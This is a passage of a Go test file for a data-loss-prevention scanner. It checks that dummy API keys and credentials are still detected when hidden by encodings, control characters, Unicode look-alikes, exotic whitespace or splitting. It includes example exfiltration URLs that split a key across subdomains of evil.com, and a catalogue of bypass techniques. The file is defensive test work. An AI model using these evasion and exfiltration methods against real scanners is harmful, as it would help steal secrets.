		t.Run(tt.name, func(t *testing.T) {
			matches := s.checkSecretsInText([]string{secret}, tt.text, "Environment Variable Leak", "env")
			if len(matches) == 0 {
				t.Errorf("expected %s hex-encoded env leak to be caught", tt.name)
			}
		})
	}
}

func TestCheckSecretsInText_DelimiterEncodedEnvSecret(t *testing.T) {
	cfg := testConfig()
	cfg.DLP.ScanEnv = true
	s := MustNew(cfg)
	defer s.Close()

	stdSecret := "DelimiterSecretValue1234"
	stdB64 := base64.StdEncoding.EncodeToString([]byte(stdSecret))
	b32 := base32.StdEncoding.EncodeToString([]byte(stdSecret))

	urlSecret := "ab~test-value" + "-for-28-byte-wk"
	urlB64 := base64.URLEncoding.EncodeToString([]byte(urlSecret))
	if urlB64 == base64.StdEncoding.EncodeToString([]byte(urlSecret)) {
		t.Skip("URL-safe and standard base64 encodings are the same for this secret")
	}

	tests := []struct {
		name    string
		secret  string
		text    string
		wantEnc string
	}{
		{"base64_spaces", stdSecret, "data: " + splitEncodedTokenForTest(t, stdB64, 5, " "), encodingBase64},
		{"base64_dots", stdSecret, "data: " + splitEncodedTokenForTest(t, stdB64, 5, "."), encodingBase64},
		{"base64_exclamations", stdSecret, "data: " + splitEncodedTokenForTest(t, stdB64, 5, "!"), encodingBase64},
		{"base64url_slashes", urlSecret, "data: " + splitEncodedTokenForTest(t, urlB64, 5, "/"), "base64url"},
		{"base32_hyphens", stdSecret, "data: " + splitEncodedTokenForTest(t, b32, 6, "-"), encodingBase32},
		{"base32_dots", stdSecret, "data: " + splitEncodedTokenForTest(t, b32, 6, "."), encodingBase32},
	}
	for _, tt := range tests {
		t.Run(tt.name, func(t *testing.T) {
			matches := s.checkSecretsInText([]string{tt.secret}, tt.text, "Environment Variable Leak", "")
			if len(matches) == 0 {
				t.Fatalf("expected delimiter-split encoded env leak to be caught")
			}
			if matches[0].Encoded != tt.wantEnc {
				t.Fatalf("Encoded = %q, want %q", matches[0].Encoded, tt.wantEnc)
			}
		})
	}
}

func TestScanTextForDLP_DoubleURLEncoding(t *testing.T) {
	cfg := testConfig()
	s := MustNew(cfg)
	defer s.Close()

	// Double URL-encode an AWS key: AKIA... → %41%4B%49%41... → %2541%254B...
	// Single QueryUnescape would only decode one layer, missing the key.
	aws := "AKIA" + strings.Repeat("Z", 16)
	singleEncoded := url.QueryEscape(aws)
	doubleEncoded := url.QueryEscape(singleEncoded)

	result := s.ScanTextForDLP(context.Background(), doubleEncoded)
	if result.Clean {
		t.Fatal("expected DLP to catch double-URL-encoded AWS key via IterativeDecode")
	}
	found := false
	for _, m := range result.Matches {
		if m.PatternName == "AWS Access ID" {
			found = true
		}
	}
	if !found {
		t.Errorf("expected AWS Access ID pattern match, got: %v", result.Matches)
	}
}

func TestScanTextForDLP_HTMLEntityEncodedSecret(t *testing.T) {
	cfg := testConfig()
	s := MustNew(cfg)
	defer s.Close()

	tests := []struct {
		name string
		text string
	}{
		{
			name: "decimal",
			text: `<input value="&#65;&#75;&#73;&#65;&#73;&#79;&#83;&#70;&#79;&#68;&#78;&#78;&#55;&#69;&#88;&#65;&#77;&#80;&#76;&#69;">`,
		},
		{
			name: "hex",
			text: `<input value="&#x41;&#x4b;&#x49;&#x41;&#x53;&#x4f;&#x53;&#x46;&#x4f;&#x44;&#x4e;&#x4e;&#x37;&#x45;&#x58;&#x41;&#x4d;&#x50;&#x4c;&#x45;">`,
		},
		{
			name: "semicolonless",
			text: `<input value="&#65&#75&#73&#65&#73&#79&#83&#70&#79&#68&#78&#78&#55&#69&#88&#65&#77&#80&#76&#69">`,
		},
		{
			name: "nested",
			text: `<input value="&amp;#65;&amp;#75;&amp;#73;&amp;#65;&amp;#73;&amp;#79;&amp;#83;&amp;#70;&amp;#79;&amp;#68;&amp;#78;&amp;#78;&amp;#55;&amp;#69;&amp;#88;&amp;#65;&amp;#77;&amp;#80;&amp;#76;&amp;#69;">`,
		},
	}
	for _, tt := range tests {
		t.Run(tt.name, func(t *testing.T) {
			result := s.ScanTextForDLP(context.Background(), tt.text)
			if result.Clean {
				t.Fatal("expected HTML-entity-encoded AWS key to be blocked")
			}
			if !hasTextDLPMatch(result.Matches, "AWS Access ID", encodingHTML) {
				t.Fatalf("expected HTML entity AWS Access ID match, got %+v", result.Matches)
			}
		})
	}
}

func TestScanTextForDLP_HTMLEntityWrappedBase64Secret(t *testing.T) {
	cfg := testConfig()
	s := MustNew(cfg)
	defer s.Close()

	secret := testAnthropicPrefix + strings.Repeat("q", 25)
	encoded := base64.StdEncoding.EncodeToString([]byte(secret))
	result := s.ScanTextForDLP(context.Background(), `<span data-token="`+htmlEntityFixture(encoded, 1)+`"></span>`)
	if result.Clean {
		t.Fatal("expected HTML-entity-wrapped base64 secret to be detected")
	}
	if !hasTextDLPMatch(result.Matches, testAnthropicName, encodingBase64) {
		t.Fatalf("expected base64 %q match after HTML decode, got %+v", testAnthropicName, result.Matches)
	}

	benign := base64.StdEncoding.EncodeToString([]byte("ordinary prose about deployment notes and support routing"))
	clean := s.ScanTextForDLP(context.Background(), `<p>`+htmlEntityFixture(benign, 1)+`</p>`)
	if !clean.Clean {
		t.Fatalf("benign HTML-entity-wrapped prose should stay clean: %+v", clean.Matches)
	}
}

func TestScanTextForDLP_InvalidHTMLEntitiesClean(t *testing.T) {
	cfg := testConfig()
	s := MustNew(cfg)
	defer s.Close()

	result := s.ScanTextForDLP(context.Background(), `literal invalid entities: &#xZZ; &#999999999999; &notasecret;`)
	if !result.Clean {
		t.Fatalf("invalid HTML entities should not synthesize a DLP match: %+v", result.Matches)
	}
}

func TestScanTextForDLP_StackedDecodeFixpoint(t *testing.T) {
	cfg := testConfig()
	s := MustNew(cfg)
	defer s.Close()

	secret := "AKIA" + "IOSFODNN7EXAMPLE"
	for _, layers := range []int{4, 5} {
		t.Run(strconv.Itoa(layers)+"_layers", func(t *testing.T) {
			result := s.ScanTextForDLP(context.Background(), "token="+stackedDLPFixture(secret, layers))
			if result.Clean {
				t.Fatalf("expected DLP to catch %d-layer encoded AWS key", layers)
			}
		})
	}
}

// TestScanTextForDLP_StackedDecodePastFormerByteCeiling proves the bounded
// fixpoint decoder no longer skips a stacked-encoded secret padded past the old
// per-candidate byte ceiling. An attacker who could inflate the encoded payload
// (e.g. inside a multi-MB request body) past a low ceiling would otherwise evade
// recursive decode entirely. The total-bytes budget keeps work bounded while
// still decoding large candidates.
func TestScanTextForDLP_StackedDecodePastFormerByteCeiling(t *testing.T) {
	cfg := testConfig()
	s := MustNew(cfg)
	defer s.Close()

	secret := "AKIA" + "IOSFODNN7EXAMPLE"
	// Pad so the outer encoded form is well over the former 64 KiB per-candidate
	// ceiling but well under the total-bytes budget.
	padded := strings.Repeat("A", 100*1024) + secret
	encoded := stackedDLPFixture(padded, 2) // hex(base64(padded)) ~ >64 KiB
	if len(encoded) <= 64*1024 {
		t.Fatalf("fixture too small (%d bytes); test would not exercise the former ceiling", len(encoded))
	}

	result := s.ScanTextForDLP(context.Background(), "token="+encoded)
	if result.Clean {
		t.Fatalf("expected DLP to catch a stacked AWS key padded past the former 64 KiB ceiling (encoded=%d bytes)", len(encoded))
	}
}

func TestScanTextForDLP_URLEncodedNullByte(t *testing.T) {
	cfg := testConfig()
	s := MustNew(cfg)
	defer s.Close()

	// URL-encoded null byte %00 in the middle of a secret. After IterativeDecode,
	// the null byte should be stripped by matchDLPPatterns and the key detected.
	key := "sk-ant-%00" + strings.Repeat("a", 25)
	result := s.ScanTextForDLP(context.Background(), key)
	if result.Clean {
		t.Fatal("expected DLP to catch key with URL-encoded null byte")
	}
	found := false
	for _, m := range result.Matches {
		if strings.Contains(m.PatternName, "Anthropic") {
			found = true
		}
	}
	if !found {
		t.Errorf("expected Anthropic API Key match, got: %v", result.Matches)
	}
}

func TestScanTextForDLP_DNSSubdomainExfil(t *testing.T) {
	cfg := testConfig()
	s := MustNew(cfg)
	defer s.Close()

	tests := []struct {
		name      string
		text      string
		wantClean bool
		wantEnc   string
	}{
		{
			name:      "secret split across subdomains",
			text:      "https://sk-ant-api03.AABBCCDD.EEFFGGHH.IIJJKKLL.evil.com/",
			wantClean: false,
			wantEnc:   "subdomain",
		},
		{
			name:      "long key in single subdomain - caught by raw match",
			text:      "https://" + testAnthropicPrefix + strings.Repeat("a", 25) + ".evil.com/",
			wantClean: false,
		},
		{
			name:      "AWS key split across subdomains",
			text:      "https://AKIA.IOSFODNN.7EXAMPLE.evil.com/",
			wantClean: false,
			wantEnc:   "subdomain",
		},
		{
			name:      "normal domain with dots - no false positive",
			text:      "https://www.google.com/search?q=hello",
			wantClean: true,
		},
	}

	for _, tt := range tests {
		t.Run(tt.name, func(t *testing.T) {
			result := s.ScanTextForDLP(context.Background(), tt.text)
			if result.Clean != tt.wantClean {
				t.Errorf("Clean = %v, want %v (matches: %v)", result.Clean, tt.wantClean, result.Matches)
			}
			if tt.wantEnc != "" {
				found := false
				for _, m := range result.Matches {
					if m.Encoded == tt.wantEnc {
						found = true
					}
				}
				if !found {
					t.Errorf("expected encoding=%q in matches, got: %v", tt.wantEnc, result.Matches)
				}
			}
		})
	}
}

func TestScanTextForDLP_ControlCharBypass(t *testing.T) {
	cfg := testConfig()
	s := MustNew(cfg)
	defer s.Close()

	// Build key at runtime to avoid gitleaks
	prefix := testAnthropicPrefix
	suffix := strings.Repeat("a", 25)

	tests := []struct {
		name    string
		ctrlStr string
	}{
		{"null_byte", "\x00"},
		{"backspace", "\x08"},
		{"tab", "\x09"},
		{"newline", "\x0a"},
		{"carriage_return", "\x0d"},
		{"vertical_tab", "\x0b"},
		{"escape", "\x1b"},
		{"DEL", "\x7f"},
	}

	for _, tt := range tests {
		t.Run(tt.name, func(t *testing.T) {
			text := prefix + tt.ctrlStr + suffix
			result := s.ScanTextForDLP(context.Background(), text)
			if result.Clean {
				t.Errorf("expected DLP to catch key with %s control char", tt.name)
			}
		})
	}
}

func TestScanTextForDLP_MultipleControlChars(t *testing.T) {
	cfg := testConfig()
	s := MustNew(cfg)
	defer s.Close()

	// Multiple control chars scattered through an AWS key
	key := "AKIA" + "\x08" + "IOSFODNN" + "\x09" + "7EXAMPLE"
	result := s.ScanTextForDLP(context.Background(), key)
	if result.Clean {
		t.Error("expected DLP to catch AWS key with multiple control chars")
	}
}

// --- DLP confusable/combining mark bypass tests ---

func TestScanTextForDLP_ConfusableBypass(t *testing.T) {
	cfg := testConfig()
	s := MustNew(cfg)
	defer s.Close()

	tests := []struct {
		name        string
		text        string
		wantPattern string
	}{
		{
			name:        "Cyrillic_a_in_Anthropic_key",
			text:        "sk-\u0430nt-" + strings.Repeat("a", 25), // Cyrillic а U+0430
			wantPattern: testAnthropicName,
		},
		{
			name:        "Armenian_a_in_Anthropic_key",
			text:        "sk-\u0561nt-" + strings.Repeat("a", 25), // Armenian ա U+0561 → 'a'
			wantPattern: testAnthropicName,
		},
		{
			name:        "Greek_A_in_AWS_key",
			text:        "\u0391KIA" + strings.Repeat("B", 16), // Greek Α U+0391 for A
			wantPattern: "AWS Access ID",
		},
	}

	for _, tt := range tests {
		t.Run(tt.name, func(t *testing.T) {
			result := s.ScanTextForDLP(context.Background(), tt.text)
			if result.Clean {
				t.Errorf("confusable bypass not caught: %s", tt.name)
			}
			found := false
			for _, m := range result.Matches {
				if strings.Contains(m.PatternName, tt.wantPattern) {
					found = true
				}
			}
			if !found {
				t.Errorf("expected %s match, got: %v", tt.wantPattern, result.Matches)
			}
		})
	}
}

// TestScanTextForDLP_ExoticWhitespaceBypass verifies that non-ASCII
// whitespace splitters embedded in a secret do not prevent DLP detection.
// This is the scanner-level regression for the StripExoticWhitespace pass
// added to the ForDLP normalization pipeline.
func TestScanTextForDLP_ExoticWhitespaceBypass(t *testing.T) {
	cfg := testConfig()
	s := MustNew(cfg)
	defer s.Close()

	suffix := strings.Repeat("a", 25)

	tests := []struct {
		name  string
		split string
	}{
		{"NBSP", "\u00A0"},
		{"ideographic_space", "\u3000"},
		{"Ogham_space", "\u1680"},
		{"Mongolian_vowel_separator", "\u180E"},
		{"en_space", "\u2002"},
		{"em_space", "\u2003"},
		{"thin_space", "\u2009"},
		{"narrow_no_break", "\u202F"},
		{"medium_math_space", "\u205F"},
		{"line_separator", "\u2028"},
		{"paragraph_separator", "\u2029"},
	}
	for _, tt := range tests {
		t.Run(tt.name, func(t *testing.T) {
			// Insert the splitter in the middle of an Anthropic-style key.
			text := "sk-ant-" + tt.split + suffix
			result := s.ScanTextForDLP(context.Background(), text)
			if result.Clean {
				t.Errorf("exotic whitespace bypass not caught (%s): %q", tt.name, text)
			}
		})
	}
}

// TestScanTextForDLP_StackedStegoVectors layers multiple evasion techniques
// on top of each other and verifies the DLP pipeline still catches the
// secret. Represents a realistic worst-case attacker combining everything
// they know against the scanner.
func TestScanTextForDLP_StackedStegoVectors(t *testing.T) {
	cfg := testConfig()
	s := MustNew(cfg)
	defer s.Close()

	suffix := strings.Repeat("a", 25)
	// sk- + Cyrillic a (U+0430) + NBSP + nt- + zero-width space + suffix.
	// Three layers: confusable homoglyph + exotic whitespace + invisible.
	text := "sk-\u0430\u00A0nt-\u200B" + suffix
	result := s.ScanTextForDLP(context.Background(), text)
	if result.Clean {
		t.Errorf("stacked stego vector bypass not caught: %q", text)
	}
}

func TestScanTextForDLP_CombiningMarkBypass(t *testing.T) {
	cfg := testConfig()
	s := MustNew(cfg)
	defer s.Close()

	// Combining long stroke overlay (U+0337) inserted into key prefix
	key := "sk-a\u0337nt-" + strings.Repeat("a", 25)
	result := s.ScanTextForDLP(context.Background(), key)
	if result.Clean {
		t.Error("expected DLP to catch key with combining mark in prefix")
	}
}

func TestScanTextForDLP_LatinSmallCapBypass(t *testing.T) {
	cfg := testConfig()
	s := MustNew(cfg)
	defer s.Close()

	// Latin small cap letters in GitHub token prefix
	key := "ghp_" + strings.Repeat("D", 40)
	// Replace 'g' with Latin Small Capital G (not in confusable map, but 'ghp_' starts with lowercase g)
	// Test combining mark + confusable in same key
	keyWithMark := "gh\u0307p_" + strings.Repeat("D", 40)
	result := s.ScanTextForDLP(context.Background(), keyWithMark)
	if result.Clean {
		t.Error("expected DLP to catch GitHub token with combining mark")
	}

	// Verify clean key still matches
	result = s.ScanTextForDLP(context.Background(), key)
	if result.Clean {
		t.Error("expected DLP to catch clean GitHub token")
	}
}

// --- DLP evasion fixes (short key, credential-in-URL) ---

func TestScanTextForDLP_ShortAnthropicKeyNoFP(t *testing.T) {
	cfg := testConfig()
	s := MustNew(cfg)
	defer s.Close()

	key := testAnthropicPrefix + strings.Repeat("A", 10)
	result := s.ScanTextForDLP(context.Background(), key)
	if !result.Clean {
		t.Errorf("false positive on short provider-like token: %v", result.Matches)
	}
}

func TestScanTextForDLP_ShortSvcAcctKeyNoFP(t *testing.T) {
	cfg := testConfig()
	s := MustNew(cfg)
	defer s.Close()

	key := "sk-svcacct-" + strings.Repeat("A", 10)
	result := s.ScanTextForDLP(context.Background(), key)
	if !result.Clean {
		t.Errorf("false positive on short provider-like token: %v", result.Matches)
	}
}

func TestScanTextForDLP_LLMProviderKeyTransformLimits(t *testing.T) {
	cfg := testConfig()
	s := MustNew(cfg)
	defer s.Close()

	key := "sk-proj-" + strings.Repeat("A", 20)
	encoded := base64.StdEncoding.EncodeToString([]byte(key))
	if result := s.ScanTextForDLP(context.Background(), encoded); result.Clean {
		t.Fatal("expected text DLP to catch base64-wrapped provider key")
	}

	reversed := reverseASCII(key)
	if result := s.ScanTextForDLP(context.Background(), reversed); !result.Clean {
		t.Fatalf("reversed provider key is not claimed coverage, got matches=%v", result.Matches)
	}
}

func reverseASCII(s string) string {
	b := []byte(s)
	for i, j := 0, len(b)-1; i < j; i, j = i+1, j-1 {
		b[i], b[j] = b[j], b[i]
	}
	return string(b)
}

func TestScanTextForDLP_CredentialInURL(t *testing.T) {
	cfg := testConfig()
	s := MustNew(cfg)
	defer s.Close()

	result := s.ScanTextForDLP(context.Background(), "connect to postgres://user:pass@host/db?password=supersecret123")
	if result.Clean {
		t.Error("expected text DLP to catch password= in connection string")
	}
}

func TestScanTextForDLP_CredentialInURL_ShortValueClean(t *testing.T) {
	cfg := testConfig()
	s := MustNew(cfg)
	defer s.Close()

	result := s.ScanTextForDLP(context.Background(), "set token=yes in the config")
	if !result.Clean {
		t.Errorf("false positive on short credential value in text: %v", result.Matches)
	}
}

// TestScanTextForDLP_CredentialInURL_NoFPOnGoAssignment documents the
// scope of the Credential in URL rule: it only fires when the credential
// key is preceded by a URL query delimiter ([?&;]), so Go source files
// that legitimately assign to credential-named struct fields do not
// false-positive. Without this, every pipelock file that handles a
// bearer token (session admin, CLI resolver, config loader) would need
// a per-file exclude-paths entry in the GitHub Action workflow.
func TestScanTextForDLP_CredentialInURL_NoFPOnGoAssignment(t *testing.T) {
	cfg := testConfig()
	s := MustNew(cfg)
	defer s.Close()

	goLines := []string{
		`ep.Token = deps.getenv(killswitch.EnvAPIToken)`,
		`user.Password = hashedValue`,
		`cfg.APIKey = loadFromFile(path)`,
		`session.Secret = base64Encode(raw)`,
		`req.APIToken = "placeholder"`,
		`h.apiToken = opts.APIToken`,
	}
	for _, line := range goLines {
		t.Run(line, func(t *testing.T) {
			result := s.ScanTextForDLP(context.Background(), line)
			if !result.Clean {
				t.Errorf("false positive on Go assignment %q: %+v", line, result.Matches)
			}
		})
	}
}

// TestScanTextForDLP_CredentialInURL_StillCatchesQueryDelimiter locks in
// the positive side of the rule: credentials in URL query strings are
// still caught. Covers the ?, &, and ; delimiters for parity with how
// browsers, form encoders, and connection strings carry parameters.
// Fake-secret values are concatenated from split literals at runtime so
// GitGuardian's hardcoded-password heuristic doesn't flag the fixtures
// themselves as a leak (see also CLAUDE.md G101 guidance for gosec).
func TestScanTextForDLP_CredentialInURL_StillCatchesQueryDelimiter(t *testing.T) {
	cfg := testConfig()
	s := MustNew(cfg)
	defer s.Close()

	longVal := "super" + "secret" + "123"
	tokenVal := "abc" + "def" + "123456"
	dbPass := "hunter" + "x" + "abcd"
	apiVal := "real" + "secret" + "123"

	positives := []string{
		"https://example.com/api?password=" + longVal,
		"https://example.com/api?x=1&token=" + tokenVal,
		"jdbc:mysql://host/db;password=" + dbPass,
		"POSTed body: username=bob&apikey=" + apiVal,
	}
	for _, s2 := range positives {
		t.Run(s2, func(t *testing.T) {
			result := s.ScanTextForDLP(context.Background(), s2)
			if result.Clean {
				t.Errorf("expected catch on %q, got clean", s2)
			}
		})
	}
}

// TestScanTextForDLP_CredentialInURL_CatchesBodyStart asserts the
// post-widening coverage for the "Credential in URL" DLP pattern. The
// regex alternation `(?m)(?:^|[?&;])` catches credentials at the very
// start of the scanned text (position 0, via ^) in addition to the
// original URL-query-delimiter path ([?&;]). Common sources: env-var
// dumps, log lines, cURL -d bodies where the first field has no
// leading & or ?.
//
// Note on whitespace: ForDLP strips ASCII control chars (including \n)
// before the regex runs, so embedded newlines collapse adjacent text.
// The positive cases below are limited to inputs that stay caught
// after that normalization. The mid-text-after-random-prose case is
// a known FN that this PR deliberately does not close (it would
// re-trigger the Go struct-assignment FP the narrowing originally
// fixed). Split literals keep GitGuardian quiet on the fixtures.
func TestScanTextForDLP_CredentialInURL_CatchesBodyStart(t *testing.T) {
	cfg := testConfig()
	s := MustNew(cfg)
	defer s.Close()

	longVal := "hunter" + "x" + "abcd"
	tokenVal := "abc" + "def" + "1234"

	positives := []string{
		"password=" + longVal,          // body-start, no leading anything
		"token=" + tokenVal,            // body-start, different key
		"?foo=bar&password=" + longVal, // classic URL query (original path)
		"; password=" + longVal,        // semicolon delimiter (cookie-style)
	}
	for _, s2 := range positives {
		t.Run(s2, func(t *testing.T) {
			result := s.ScanTextForDLP(context.Background(), s2)
			if result.Clean {
				t.Errorf("expected catch on %q, got clean", s2)
			}
		})
	}
}

func TestScanTextForDLP_CredentialInURLGrammar(t *testing.T) {
	s := MustNew(testConfig())
	defer s.Close()

	positives := []struct {
		name     string
		text     string
		encoding string
	}{
		{name: "line start", text: "token=abcdef123456"},
		{name: "query", text: "?token=abcdef123456"},
		{name: "ampersand", text: "&secret=abcdef123456"},
		{name: "split keyword", text: "tok en=abcdef123456", encoding: "whitespace"},
		{name: "split value", text: "token=abcdef 123456", encoding: "whitespace"},
		{name: "url encoded", text: "api_key%3DZ9x8y7w6v5u4", encoding: "url"},
		{name: "spaced query", text: "GET /p? token = abcdef123456"},
		{name: "callback", text: "https://api.vendor.example/cb?api_key=Z9x8y7w6v5u4"},
	}
	for _, tc := range positives {
		t.Run("positive/"+tc.name, func(t *testing.T) {
			result := s.ScanTextForDLP(context.Background(), tc.text)
			if result.Clean || !hasTextDLPMatch(result.Matches, "Credential in URL", tc.encoding) {
				t.Fatalf("Credential in URL missed %q: %+v", tc.text, result.Matches)
			}
		})
	}

	negatives := []string{
		`secret = bytes.fromhex("0011223344556677")`,
		`SECRET = os.Getenv("X")`,
		"token = $(get_token)",
		"token=${VAR}",
	}
	for _, text := range negatives {
		t.Run("negative/"+text, func(t *testing.T) {
			if result := s.ScanTextForDLP(context.Background(), text); !result.Clean {
				t.Fatalf("spaced source assignment must stay clean: %+v", result.Matches)
			}
		})
	}
}

func TestScanTextForDLP_CredentialInURLTabResidual(t *testing.T) {
	s := MustNew(testConfig())
	defer s.Close()

	// ForDLP strips tabs before the whitespace view can preserve offsets, so
	// tab-aligned source assignments remain a documented false positive.
	result := s.ScanTextForDLP(context.Background(), "passwd\t=\tabcdef123456")
	if result.Clean || !hasTextDLPMatch(result.Matches, "Credential in URL", "") {
		t.Fatalf("tab residual must remain covered: %+v", result.Matches)
	}
}

func TestScanTextForDLP_CredentialInURLPreservesWhitespaceViewSpans(t *testing.T) {
	cfg := testConfig()
	cfg.DLP.Patterns = append(cfg.DLP.Patterns, config.DLPPattern{
		Name: "view sentinel", Regex: `VIEWSENTINEL`, Severity: config.SeverityHigh,
	})
	s := MustNew(cfg)
	defer s.Close()

	text := "secret = bytes.fromhex(\"00\")\nordinary note VIEWSENTINEL"
	result := s.ScanTextForDLP(context.Background(), text)
	cleaned := normalize.ForDLP(text)
	compacted, offsets := compactTextDLPWhitespaceWithOffsets(cleaned)
	sentinelStart := strings.Index(compacted, "VIEWSENTINEL")
	if sentinelStart < 0 {
		t.Fatal("compacted view lost VIEWSENTINEL")
	}
	for i := range "VIEWSENTINEL" {
		if got := cleaned[offsets[sentinelStart+i]]; got != "VIEWSENTINEL"[i] {
			t.Fatalf("offset[%d] indexes %q, want %q", sentinelStart+i, got, "VIEWSENTINEL"[i])
		}
	}
	for _, match := range result.Matches {
		if match.PatternName != "view sentinel" || match.Encoded != "whitespace" {
			continue
		}
		assertSpanSlice(t, compacted, match.Span(), "VIEWSENTINEL")
		return
	}
	t.Fatalf("missing whitespace VIEWSENTINEL match: %+v", result.Matches)
}

func TestCredentialURLWhitespaceMatchAllowed(t *testing.T) {
	tests := []struct {
		name   string
		source string
		start  int
		end    int
		want   bool
	}{
		{name: "adjacent line start", source: "token=abcdef123456", start: 0, end: len("token=abcdef123456"), want: true},
		{name: "spaced line start", source: "token = abcdef123456", start: 0, end: len("token=abcdef123456"), want: false},
		{name: "delimiter keeps whitespace", source: "? token = abcdef123456", start: 0, end: len("?token=abcdef123456"), want: true},
		{name: "invalid span stays detected", source: "token=abcdef123456", start: -1, end: 2, want: true},
		{name: "empty span stays detected", source: "token=abcdef123456", start: 3, end: 3, want: true},
		{name: "missing equals stays detected", source: "tokenabcdef123456", start: 0, end: len("tokenabcdef123456"), want: true},
	}
	for _, tc := range tests {
		t.Run(tc.name, func(t *testing.T) {
			compacted, offsets := compactTextDLPWhitespaceWithOffsets(tc.source)
			if got := credentialURLWhitespaceMatchAllowed(compacted, tc.source, offsets, tc.start, tc.end); got != tc.want {
				t.Fatalf("credentialURLWhitespaceMatchAllowed(%q) = %v, want %v", tc.source, got, tc.want)
			}
		})
	}

	compacted, offsets := compactTextDLPWhitespaceWithOffsets("token=abcdef123456")
	if !credentialURLWhitespaceMatchAllowed(compacted, "token=abcdef123456", nil, 0, len(compacted)) {
		t.Fatal("missing offset context must stay detected")
	}
	badOffsets := append([]int(nil), offsets...)
	badOffsets[strings.IndexByte(compacted, '=')] = 0
	if !credentialURLWhitespaceMatchAllowed(compacted, "token=abcdef123456", badOffsets, 0, len(compacted)) {
		t.Fatal("invalid source mapping must stay detected")
	}
}

func TestHasWhitespaceAdjacentToByte(t *testing.T) {
	tests := []struct {
		name string
		text string
		at   int
		want bool
	}{
		{name: "left", text: "token =value", at: strings.IndexByte("token =value", '='), want: true},
		{name: "right", text: "token= value", at: strings.IndexByte("token= value", '='), want: true},
		{name: "unicode right", text: "token=\u00a0value", at: strings.IndexByte("token=\u00a0value", '='), want: true},
		{name: "adjacent", text: "token=value", at: strings.IndexByte("token=value", '='), want: false},
		{name: "edge", text: "=", at: 0, want: false},
	}
	for _, tc := range tests {
		t.Run(tc.name, func(t *testing.T) {
			if got := hasWhitespaceAdjacentToByte(tc.text, tc.at); got != tc.want {
				t.Fatalf("hasWhitespaceAdjacentToByte(%q, %d) = %v, want %v", tc.text, tc.at, got, tc.want)
			}
		})
	}
}

// TestScanTextForDLP_CredentialInURL_SkipsStructAssignment asserts the
// narrowing from the earlier round is still in effect: Go struct-style
// assignments where the credential key is preceded by a word-char or
// dot must NOT trigger the pattern. Without this assertion a future
// widening could accidentally re-introduce the tree-wide FP that the
// narrowing closed.
func TestScanTextForDLP_CredentialInURL_SkipsStructAssignment(t *testing.T) {
	cfg := testConfig()
	s := MustNew(cfg)
	defer s.Close()

	longVal := "hunter" + "x" + "abcd"

	// Go struct assignments - the credential key is preceded by `.` or
	// another word char, not ^ or [?&;]. These must stay clean.
	negatives := []string{
		"ep.Token = " + longVal,
		"req.APIKey = " + longVal,
		"MyStruct{Password: " + longVal + "}",
	}
	for _, s2 := range negatives {
		t.Run(s2, func(t *testing.T) {
			result := s.ScanTextForDLP(context.Background(), s2)
			// Accept either cleanly missed OR caught by a different
			// pattern (e.g., entropy); just ensure the test name
			// captures the intent rather than asserting the wrong
			// pattern name.
			for _, m := range result.Matches {
				if m.PatternName == "Credential in URL" {
					t.Errorf("expected Credential-in-URL to skip %q, but it matched", s2)
				}
			}
		})
	}
}

func TestScanTextForDLP_EthereumAddressOptIn(t *testing.T) {
	cfg := testConfig()
	cfg.DLP.Patterns = append(cfg.DLP.Patterns, config.DLPPattern{
		Name: "Ethereum Address", Regex: `0x[0-9a-fA-F]{40}\b`, Severity: "high",
	})
	s := MustNew(cfg)
	defer s.Close()

	addr := "0x" + "d8dA6BF26964aF9D" + "7eEd9e03E53415D37aA96045"

	t.Run("plaintext", func(t *testing.T) {
		result := s.ScanTextForDLP(context.Background(), "Send to "+addr)
		if result.Clean {
			t.Error("expected ETH address to be caught")
		}
	})

	t.Run("base64_encoded", func(t *testing.T) {
		encoded := base64.StdEncoding.EncodeToString([]byte(addr))
		result := s.ScanTextForDLP(context.Background(), encoded)
		if result.Clean {
			t.Error("expected base64-encoded ETH address to be caught")
		}
	})
}

func TestScanTextForDLP_EnvVarSecret(t *testing.T) {
	cfg := testConfig()
	s := MustNew(cfg)
	defer s.Close()

	tests := []struct {
		name string
		text string
	}{
		{
			name: "AWS_SECRET_ACCESS_KEY",
			text: "AWS_SECRET_ACCESS_KEY=" + "wJal" + "rXUt" + "nFEM" + "I/K7" + "MDEN" + "G/bP" + "xRfi" + "CYEXAMPLEKEY",
		},
		{
			name: "STRIPE_SECRET_KEY",
			text: "STRIPE_SECRET_KEY=" + "sk_test_" + "EXAMPLEKEY12345678901234",
		},
		{
			name: "CLIENT_SECRET",
			text: "CLIENT_SECRET=" + "supersecretvalue1234",
		},
		{
			name: "DB_PASSWORD",
			text: "DB_PASSWORD=s3cretP4ssw0rd_EXAMPLE",
		},
		{
			name: "MY_API_KEY",
			text: "MY_API_KEY=" + "abcdefghij1234567890",
		},
	}

	for _, tt := range tests {
		t.Run(tt.name, func(t *testing.T) {
			result := s.ScanTextForDLP(context.Background(), tt.text)
			if result.Clean {
				t.Errorf("expected env var credential to be caught: %s", tt.text)
			}
		})
	}
}

func TestScanTextForDLP_EnvVarSecret_ShortValueClean(t *testing.T) {
	cfg := testConfig()
	s := MustNew(cfg)
	defer s.Close()

	// Short values (under 8 chars) should not trigger.
	result := s.ScanTextForDLP(context.Background(), "MY_SECRET=true")
	if !result.Clean {
		t.Errorf("false positive on short env var value: %v", result.Matches)
	}
}

func TestScanTextForDLP_EnvVarSecret_BenignUppercaseClean(t *testing.T) {
	cfg := testConfig()
	s := MustNew(cfg)
	defer s.Close()

	// Uppercase names containing keywords as substrings must not FP.
	benign := []string{
		"DB_PASSWORD_POLICY=must_be_strong",
		"ACCESS_TOKEN_EXPIRY=3600secs",
		"APP_TOKEN_BUCKET=abcdefghij",
		"API_KEY_LENGTH=1234567890",
		"SECRET_ROTATION_DAYS=365days_minimum",
	}
	for _, text := range benign {
		t.Run(text, func(t *testing.T) {
			result := s.ScanTextForDLP(context.Background(), text)
			if !result.Clean {
				t.Errorf("false positive on benign env var: %v", result.Matches)
			}
		})
	}
}

// --- File Secret Text DLP Tests ---

func TestScanTextForDLP_FileSecretRawMatch(t *testing.T) {
	dir := t.TempDir()
	path := filepath.Join(dir, "secrets.txt")
	secret := "MyFileSecret" + "Value1234"
	if err := os.WriteFile(path, []byte(secret+"\n"), 0o600); err != nil {
		t.Fatal(err)
	}

	cfg := testConfig()
	cfg.DLP.SecretsFile = path
	s := MustNew(cfg)
	defer s.Close()

	result := s.ScanTextForDLP(context.Background(), "Here is the secret: "+secret)
	if result.Clean {
		t.Error("expected file secret to be detected in text")
	}
	found := false
	for _, m := range result.Matches {
		if m.PatternName == "Known Secret Leak" {
			found = true
		}
	}
	if !found {
